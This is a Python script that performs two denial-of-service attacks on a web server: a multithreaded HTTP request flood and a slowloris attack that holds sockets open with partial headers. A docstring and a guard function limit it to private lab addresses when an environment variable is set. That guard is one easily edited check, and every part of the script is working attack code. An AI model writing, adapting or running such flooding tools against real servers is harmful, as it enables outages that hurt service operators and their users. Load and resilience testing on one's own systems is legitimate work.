#!/usr/bin/env python3
"""HTTP flood and slowloris against a lab web server you own.

LAB ONLY. Set I_OWN_THIS_NETWORK=yes and target a private (RFC1918) address;
the script refuses otherwise.

Usage:
  I_OWN_THIS_NETWORK=yes python3 http_flood.py flood    <ip> [port] [seconds] [threads]
  I_OWN_THIS_NETWORK=yes python3 http_flood.py slowloris <ip> [port] [sockets] [seconds]
"""

import ipaddress
import os
import socket
import sys
import threading
import time


def guard(ip: str) -> None:
    if os.environ.get("I_OWN_THIS_NETWORK") != "yes":
        sys.exit("Refusing: set I_OWN_THIS_NETWORK=yes to confirm authorization.")
    if not ipaddress.ip_address(ip).is_private:
        sys.exit(f"Refusing: {ip} is not a private address. Lab targets only.")


def flood(ip, port=80, seconds=10, threads=50):
    stop = time.time() + seconds
    count = [0]
    lock = threading.Lock()

    def worker():
        req = (f"GET / HTTP/1.1\r\nHost: {ip}\r\n"
               "User-Agent: lab-flood\r\nConnection: keep-alive\r\n\r\n").encode()
        while time.time() < stop:
            try:
                s = socket.create_connection((ip, port), timeout=2)
                for _ in range(20):
                    s.sendall(req)
                    with lock:
                        count[0] += 1
                s.close()
            except OSError:
                pass

    ts = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    [t.start() for t in ts]
    [t.join() for t in ts]
    print(f"sent ~{count[0]} requests over {seconds}s with {threads} threads")


def slowloris(ip, port=80, sockets=100, seconds=30):
    """Open many connections and dribble partial headers to exhaust the server."""
    conns = []
    for _ in range(sockets):
        try:
            s = socket.create_connection((ip, port), timeout=3)
            s.sendall(f"GET /?{time.time()} HTTP/1.1\r\nHost: {ip}\r\n".encode())
            conns.append(s)
        except OSError:
            pass
    print(f"opened {len(conns)} slowloris sockets")
    stop = time.time() + seconds
    while time.time() < stop and conns:
        for s in list(conns):
            try:
                s.sendall(b"X-a: b\r\n")  # keep-alive dribble, never finish headers
            except OSError:
                conns.remove(s)
        time.sleep(10)
    for s in conns:
        s.close()


def main():
    if len(sys.argv) < 3:
        sys.exit(__doc__)
    mode, ip = sys.argv[1], sys.argv[2]
    guard(ip)
    if mode == "flood":
        flood(ip, int(sys.argv[3]) if len(sys.argv) > 3 else 80,
              int(sys.argv[4]) if len(sys.argv) > 4 else 10,
              int(sys.argv[5]) if len(sys.argv) > 5 else 50)
    elif mode == "slowloris":
        slowloris(ip, int(sys.argv[3]) if len(sys.argv) > 3 else 80,
                  int(sys.argv[4]) if len(sys.argv) > 4 else 100,
                  int(sys.argv[5]) if len(sys.argv) > 5 else 30)
    else:
        sys.exit(__doc__)


if __name__ == "__main__":
    main()
